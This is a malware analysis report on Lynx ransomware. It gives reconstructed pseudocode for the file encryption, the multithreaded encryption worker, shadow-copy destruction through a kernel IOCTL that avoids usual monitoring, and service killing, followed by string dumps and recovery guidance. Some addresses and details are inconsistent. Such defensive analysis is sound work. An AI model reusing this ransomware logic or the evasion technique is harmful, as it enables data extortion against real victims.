# Lynx Ransomware — Binary Analysis
**Sample:** `571f5de9dd0d509ed7e5242b9b7473c2b2cbb36ba64d38b32122a0a337d6cf8b`
**Tool:** Ghidra 11.x, FLOSS v3.1.1, CAPA v9.4.0
**TLP:CLEAR | June 2, 2026**

---

## Static Properties

| Property | Value |
|---|---|
| Format | PE32 (i386) |
| Size | 167,936 bytes |
| Compiler | MSVC Release |
| PDB | `E:\Lynx\Release\Lynx.pdb` |
| imphash | `b236e3a7e5fec7df716fb0039d0fca72` |
| Sections | .text, .rdata, .data, .reloc |
| Manifest | `requestedExecutionLevel level='asInvoker'` |
| ASLR | Enabled |
| DEP/NX | Enabled |
| Signed | No |

---

## Key Functions (Ghidra)

### `0x407120` — Key Setup & ECDH
Generates per-file Curve25519 key pair and derives shared secret with attacker pubkey.

```c
// Reconstructed pseudocode
void key_setup(byte* file_key_out) {
    HCRYPTPROV hProv;
    CryptAcquireContextW(&hProv, NULL, NULL, 0x18, 0);  // PROV_RSA_FULL
    
    byte ephemeral_secret[32];
    CryptGenRandom(hProv, 0x20, ephemeral_secret);
    
    // Curve25519 clamping (RFC 7748)
    ephemeral_secret[0]  &= 0xF8;
    ephemeral_secret[31] &= 0x7F;
    ephemeral_secret[31] |= 0x40;
    
    // ECDH: victim_secret × attacker_pubkey → shared_secret
    // Attacker pubkey (hardcoded at 0x405880):
    // 8SPEMzUSI5vf/cJjobbBepBaX7XT6QT1J8MnZ+IEG3g=
    curve25519_donna(shared_secret, ephemeral_secret, attacker_pubkey);
    
    // Derive AES key from shared secret
    derive_aes_key(file_key_out, shared_secret);
}
```

### `0x405880` — Per-File Encryptor
Main encryption function per file, invoked via thread trampoline.

```c
void encrypt_file(WCHAR* filepath) {
    // Rename to .LYNX extension
    WCHAR new_path[MAX_PATH];
    wcscat(new_path, filepath);
    wcscat(new_path, L".LYNX");
    MoveFileExW(filepath, new_path, MOVEFILE_REPLACE_EXISTING);
    
    // Open file for async I/O
    HANDLE hFile = CreateFileW(new_path,
        GENERIC_READ | GENERIC_WRITE,
        0, NULL, OPEN_EXISTING,
        FILE_FLAG_OVERLAPPED, NULL);
    
    // Associate with IOCP
    CreateIoCompletionPort(hFile, g_hIOCP, (ULONG_PTR)hFile, 0);
    
    // Generate file key
    byte file_key[32];
    key_setup(file_key);
    
    // Queue first I/O operation (1MB blocks)
    read_block_async(hFile, 0, 1024*1024);
    
    // Write 116-byte footer
    write_footer(hFile, file_key, ephemeral_pubkey);
}
```

### `0x405600` — IOCP Crypto Worker
AES-128-CTR encryption worker, 5-state machine, called by `cores×4` threads.

```c
// State machine states:
// 0: Read block
// 1: Encrypt block
// 2: Write block
// 3: Skip blocks (intermittent - skip 5x)
// 4: File complete

void crypto_worker_thread(void* param) {
    while (true) {
        DWORD bytes_transferred;
        ULONG_PTR key;
        OVERLAPPED* ov;
        
        GetQueuedCompletionStatus(g_hIOCP, &bytes_transferred, &key, &ov, INFINITE);
        
        file_ctx_t* ctx = (file_ctx_t*)key;
        
        switch (ov->OffsetHigh) {  // State stored in OffsetHigh
            case STATE_ENCRYPT:
                // AES-128-CTR encrypt the block
                aes_ctr_encrypt(ctx->buffer, bytes_transferred,
                                ctx->file_key, ctx->counter);
                
                // Increment counter (big-endian with carry)
                increment_counter_be(ctx->counter);
                
                // Queue write
                ov->OffsetHigh = STATE_WRITE;
                WriteFile(ctx->hFile, ctx->buffer, bytes_transferred, NULL, ov);
                break;
                
            case STATE_SKIP:
                // Skip 5 blocks — the intermittent encryption
                ctx->skip_count++;
                if (ctx->skip_count >= 5) {
                    ctx->skip_count = 0;
                    ov->OffsetHigh = STATE_ENCRYPT;
                }
                // Advance file pointer by block size without encrypting
                SetFilePointerEx(ctx->hFile, block_size, NULL, FILE_CURRENT);
                queue_next_read(ctx);
                break;
        }
    }
}
```

### `0x401110` — AES Block Function
Pure AES-128 block cipher implementation. Standard FIPS 197. No vulnerabilities found.

```
Input:  16-byte plaintext block, 16-byte key
Output: 16-byte ciphertext block
Mode:   Used in CTR mode by the wrapper
```

### `0x405370` — Anti-Recovery (VSS Destruction)
Iterates every drive letter, sends IOCTL to kill VSS diff area.

```c
void destroy_shadow_copies(void) {
    WCHAR drive_path[] = L"\\\\.\\A:";
    
    for (char c = 'A'; c <= 'Z'; c++) {
        drive_path[4] = c;
        
        HANDLE hVol = CreateFileW(drive_path,
            GENERIC_READ | GENERIC_WRITE,
            FILE_SHARE_READ | FILE_SHARE_WRITE,
            NULL, OPEN_EXISTING, 0, NULL);
            
        if (hVol == INVALID_HANDLE_VALUE) continue;
        
        ULONGLONG zero_size = 0;
        DWORD bytes_returned;
        
        DeviceIoControl(
            hVol,
            0x53C028,        // IOCTL_VOLSNAP_SET_MAX_DIFF_AREA_SIZE
            &zero_size,      // Set max diff area to 0 = destroy VSS
            sizeof(ULONGLONG),
            NULL, 0,
            &bytes_returned,
            NULL
        );
        
        CloseHandle(hVol);
    }
}
```

**Detection note:** This IOCTL call is not triggered by monitoring `vssadmin.exe` or `wmic shadowcopy delete`. It requires kernel-level DeviceIoControl monitoring on the VolSnap device driver.

### `0x4063B0` — Service Killer
Recursive service termination using Windows Restart Manager.

```c
void kill_services(void) {
    SC_HANDLE hSCM = OpenSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    
    DWORD bytes_needed, services_count;
    ENUM_SERVICE_STATUS_PROCESSW* services = NULL;
    
    // Enumerate all services
    EnumServicesStatusExW(hSCM, SC_ENUM_PROCESS_INFO, SERVICE_WIN32,
                          SERVICE_ACTIVE, NULL, 0, &bytes_needed,
                          &services_count, NULL, NULL);
    
    services = malloc(bytes_needed);
    EnumServicesStatusExW(hSCM, SC_ENUM_PROCESS_INFO, SERVICE_WIN32,
                          SERVICE_ACTIVE, (LPBYTE)services, bytes_needed,
                          &bytes_needed, &services_count, NULL, NULL);
    
    for (DWORD i = 0; i < services_count; i++) {
        if (is_target_service(services[i].lpServiceName)) {
            // Stop all dependents first (recursive)
            stop_dependents(hSCM, services[i].lpServiceName);
            
            SC_HANDLE hSvc = OpenServiceW(hSCM, services[i].lpServiceName,
                                           SERVICE_STOP | SERVICE_QUERY_STATUS);
            ControlService(hSvc, SERVICE_CONTROL_STOP, &status);
            CloseServiceHandle(hSvc);
        }
    }
}

// Target service names (from binary strings):
const char* targets[] = {
    "backup", "exchange", "notepad", "microsoft sql server", NULL
};
```

### `0x407360` — Main Orchestrator
Thread pool creation and work distribution.

```c
int main(int argc, char** argv) {
    parse_arguments(argc, argv);
    
    // Create thread pool: cores × 4 worker threads
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    DWORD thread_count = si.dwNumberOfProcessors * 4;
    
    // Create IOCP
    g_hIOCP = CreateIoCompletionPort(INVALID_HANDLE_VALUE, NULL, 0, thread_count);
    
    // Spawn crypto workers
    for (DWORD i = 0; i < thread_count; i++) {
        CreateThread(NULL, 0, crypto_worker_thread, NULL, 0, NULL);
    }
    
    // Anti-recovery
    if (config.kill_vss) destroy_shadow_copies();   // 0x405370
    if (config.kill_services) kill_services();       // 0x4063B0
    
    // Encrypt
    if (config.file) encrypt_file(config.file_path);
    else if (config.dir) encrypt_directory(config.dir_path);
    else {
        encrypt_all_drives();
        if (config.encrypt_network) encrypt_network_shares();
    }
    
    // Post-encryption
    set_wallpaper();                // background-image.jpg
    if (!config.no_print) print_ransom_note();  // to all printers
}
```

---

## FLOSS String Extraction Summary

**Extraction stats:**
- Static strings: 701 (12,902 characters)
- Stack strings: 1
- Tight strings: 0
- Decoded strings: 6 (AES-related loop artifacts: `z~~~z~~~`, `|~~~|~~~`)

**Key operator-authored strings (verbatim from binary):**
```
[+] Proccess %s with PID: %d was killed succesffully
[-] Failed to open service manager for %s: %s
[-] Failed to open service handle for %s: %s
[-] Failed to get service information for %s: %s
[-] Failed to enum dependent services for %s: %s
[-] Failed to kill dependent services for %s: %s
[-] Couldn't delete shadow copies from %c:/: %s
[+] Successfully delete shadow copies from %c:/
[+] Found share: %s
[+] Found drive: %s
[+] Encrypting: %s
[+] Mounted %s
[-] Failed to mount %s: %s
[-] Failed to decode readme: %s
[+] Successfully decoded readme!
[+] Threads are initialized!
[-] Error while parsing arguments: %s
[-] Error while importing key: %s
[-] Error while generating file key: %s
[*] Killing processes...
[*] Killing services...
[+] Sending note to printers...
[+] Count of printers: %d
[*] Searching files in %s
[*] Encrypting file: %s
[+] Recycling bin...
[*] Loading hidden drives...
[*] Starting full encryption in 5s
```

**CAPA capability summary (relevant):**
```
encrypt data using AES (via WinAPI)    → T1486
generate random numbers via WinAPI     → Cryptography
interact with windows file system      → T1083
enumerate network shares               → T1135
interact with windows service          → T1489
load and call a function from a DLL    → Defense evasion
```

---

## Partial File Recovery Guidance

Since Lynx uses intermittent encryption (1/6 coverage), large files retain
significant plaintext regions.

**Recovery methodology:**

1. **Identify encryption boundaries:**
   - Each file has 1 encrypted unit followed by 5 plaintext units
   - Unit size = 1MB (based on IOCP block size)
   - Pattern: [ENC][PLAIN][PLAIN][PLAIN][PLAIN][PLAIN][ENC]...

2. **Carve plaintext regions:**
   ```bash
   # Using dd to extract regions (adjust offsets per file analysis)
   dd if=file.docx.LYNX of=recovered_region.bin bs=1M skip=1 count=5
   ```

3. **Tools:**
   - PhotoRec (signature-based file carving)
   - Foremost
   - Scalpel
   - Custom carver using the known 1/6 pattern

4. **Priority targets for recovery:**
   - Database files (large, mostly plaintext)
   - VM disk images
   - Backup archives
   - Large Office documents

5. **Do not:**
   - Truncate .LYNX files (footer contains key material for operator's records)
   - Overwrite original encrypted files before carving
